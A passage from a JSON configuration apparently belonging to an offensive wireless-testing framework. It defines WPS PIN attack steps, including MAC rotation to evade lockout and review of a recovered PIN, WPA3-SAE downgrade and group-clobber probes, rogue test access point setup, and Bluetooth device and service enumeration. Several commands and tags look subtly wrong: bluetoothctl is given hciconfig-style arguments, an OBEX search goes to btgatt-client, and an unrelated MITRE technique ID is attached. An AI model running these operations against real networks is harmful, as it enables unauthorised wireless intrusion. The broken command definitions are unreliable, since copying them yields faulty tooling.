              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/wps/reaver.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Evidence Hash",
          "label": "Wps Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/wps/reaver.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pin Attempt Count",
          "label": "Pin Attempt Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_pin_attempt_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/wps/attempts.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Mac Rotate On Lockout",
          "label": "Mac Rotate On Lockout",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_mac_rotate_on_lockout_macchanger.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "macchanger",
          "args": [
            "-r",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wps Report Build",
          "label": "Wps Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_wps_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "wps_report.py",
            "--in",
            "{artifacts}/wps/",
            "--out",
            "{artifacts}/wps_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Recovered Pin Review",
          "label": "Recovered Pin Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wps_attacks_recovered_pin_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            },
            {
              "key": "channel",
              "type": "text",
              "required": false,
              "default": "",
              "help": "channel"
            },
            {
              "key": "pin",
              "type": "text",
              "required": false,
              "default": "",
              "help": "pin"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/wps/pin.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "high",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.wpa3-dragonfly",
      "phase": "wireless",
      "label": "WPA3 DRAGONFLY",
      "summary": "WPA3-SAE Dragonfly and transition mode weakness testing",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "wlan0mon"
        },
        {
          "key": "bssid",
          "type": "target",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "Sae Commit Extract",
          "label": "Sae Commit Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_commit_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/wpa3/sae.pcap",
            "-Y",
            "wlan.rsn.akms==00-0f-ac-8",
            "-T",
            "fields",
            "-e",
            "wlan.sa"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Pmf Required Check",
          "label": "Pmf Required Check",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_pmf_required_check_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/wpa3/sae.pcap",
            "-T",
            "fields",
            "-e",
            "wlan.rsn.capabilities",
            "-Y",
            "wlan.fc.type_subtype==8"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sae Commit Timing Probe",
          "label": "Sae Commit Timing Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_commit_timing_probe_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "sae_timing.py",
            "--bssid",
            "{bssid}",
            "--iface",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Dragonslip Downgrade Probe",
          "label": "Dragonslip Downgrade Probe",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_dragonslip_downgrade_probe_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "dragonslip.py",
            "--bssid",
            "{bssid}",
            "--iface",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sae Group Clobber Test",
          "label": "Sae Group Clobber Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_group_clobber_test_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "sae_groups.py",
            "--groups",
            "19,20,21",
            "--bssid",
            "{bssid}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Beacon Capture",
          "label": "Wpa3 Beacon Capture",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_beacon_capture_airodump_ng.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "airodump-ng",
          "args": [
            "{iface}",
            "--bssid",
            "{bssid}",
            "-w",
            "{artifacts}/wpa3/beacons"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Rsn Sae Marker Hunt",
          "label": "Rsn Sae Marker Hunt",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_rsn_sae_marker_hunt_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "SAE|PMF|wpa3",
            "{artifacts}/wpa3/beacons-01.csv"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Test Ap Spawn",
          "label": "Wpa3 Test Ap Spawn",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_test_ap_spawn_hostapd.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "hostapd",
          "args": [
            "{artifacts}/wpa3/test_ap.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Ap Conf Build",
          "label": "Wpa3 Ap Conf Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_ap_conf_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "hostapd_wpa3_gen.py",
            "--ssid",
            "TS-WPA3-TEST",
            "--out",
            "{artifacts}/wpa3/test_ap.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sae Client Connect Test",
          "label": "Sae Client Connect Test",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_client_connect_test_wpa_supplicant.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "wpa_supplicant",
          "args": [
            "-i",
            "wlan0",
            "-c",
            "{artifacts}/wpa3/sae_client.conf"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Cap Verify",
          "label": "Wpa3 Cap Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_cap_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/wpa3/beacons-01.cap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Evidence Hash",
          "label": "Wpa3 Evidence Hash",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_evidence_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{artifacts}/wpa3/sae.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sae Frame Count",
          "label": "Sae Frame Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_frame_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/wpa3/sae_frames.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Sae Peer Dedup",
          "label": "Sae Peer Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_sae_peer_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/wpa3/peers.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Wpa3 Report Build",
          "label": "Wpa3 Report Build",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_wpa3_report_build_python3.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "python3",
          "args": [
            "wpa3_report.py",
            "--in",
            "{artifacts}/wpa3/",
            "--out",
            "{artifacts}/wpa3_report.json"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Probe Result Review",
          "label": "Probe Result Review",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_wpa3_dragonfly_probe_result_review_cat.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "bssid",
              "type": "text",
              "required": false,
              "default": "",
              "help": "bssid"
            }
          ],
          "runner": "script",
          "binary": "cat",
          "args": [
            "{artifacts}/wpa3/results.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        }
      ]
    },
    {
      "id": "wireless.bt-recon",
      "phase": "wireless",
      "label": "BLUETOOTH RECON",
      "summary": "Classic Bluetooth device discovery and service enumeration",
      "risk": "R2",
      "noise": "medium",
      "mitre": [
        "T1552.004"
      ],
      "platforms": [
        "linux"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 900,
      "opsec_safe": false,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "asset:ap"
      ],
      "inputs": [
        {
          "key": "iface",
          "type": "text",
          "required": false,
          "default": "hci0"
        },
        {
          "key": "btaddr",
          "type": "mac",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "Adapter Status Pull",
          "label": "Adapter Status Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_adapter_status_pull_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Adapter Up Enable",
          "label": "Adapter Up Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_adapter_up_enable_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "{iface}",
            "up"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Adapter Scan Enable",
          "label": "Adapter Scan Enable",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_adapter_scan_enable_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "{iface}",
            "pscan",
            "sscan"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Inquiry Device Scan",
          "label": "Inquiry Device Scan",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_inquiry_device_scan_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "scan",
            "{iface}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Name Lookup Sweep",
          "label": "Name Lookup Sweep",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_name_lookup_sweep_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "name",
            "{btaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Remote Info Pull",
          "label": "Remote Info Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_remote_info_pull_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "info",
            "{btaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Devices List Pull",
          "label": "Devices List Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_devices_list_pull_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "devices"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Info Target Pull",
          "label": "Info Target Pull",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_info_target_pull_bluetoothctl.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "bluetoothctl",
          "args": [
            "info",
            "{btaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Service Browse Target",
          "label": "Service Browse Target",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_service_browse_target_btgatt_client.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "btgatt-client",
          "args": [
            "browse",
            "{btaddr}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Obex Ftp Search",
          "label": "Obex Ftp Search",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_obex_ftp_search_btgatt_client.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "btgatt-client",
          "args": [
            "search",
            "--bdaddr",
            "{btaddr}",
            "OBEX"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Hci Traffic Monitor",
          "label": "Hci Traffic Monitor",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_hci_traffic_monitor_btmon.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "btmon",
          "args": [
            "-w",
            "{artifacts}/bt/btmon.log"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Frames Extract",
          "label": "Bt Frames Extract",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_frames_extract_tshark.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-r",
            "{artifacts}/bt/bt_capture.pcap",
            "-Y",
            "bluetooth.hci_h4",
            "-T",
            "fields",
            "-e",
            "bluetooth.src",
            "-e",
            "bluetooth.dst"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Spp Service Marker",
          "label": "Spp Service Marker",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_spp_service_marker_grep.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "grep",
          "args": [
            "-iE",
            "Serial Port|OBEX|Headset",
            "{artifacts}/bt/sdp.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Device Dedup",
          "label": "Bt Device Dedup",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_device_dedup_sort.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "sort",
          "args": [
            "-u",
            "{artifacts}/bt/devices.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Device Count",
          "label": "Bt Device Count",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_device_count_wc.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "wc",
          "args": [
            "-l",
            "{artifacts}/bt/devices.txt"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "medium",
          "opsec_safe": false,
          "idempotent": true
        },
        {
          "name": "Bt Capture Verify",
          "label": "Bt Capture Verify",
          "timeout": 900,
          "parser": "lines",
          "out_file": "wireless_bt_recon_bt_capture_verify_file.txt",
          "inputs": [
            {
              "key": "iface",
              "type": "text",
              "required": false,
              "default": "",
              "help": "iface"
            },
            {
              "key": "btaddr",
              "type": "text",
              "required": false,
              "default": "",
              "help": "btaddr"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{artifacts}/bt/bt_capture.pcap"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
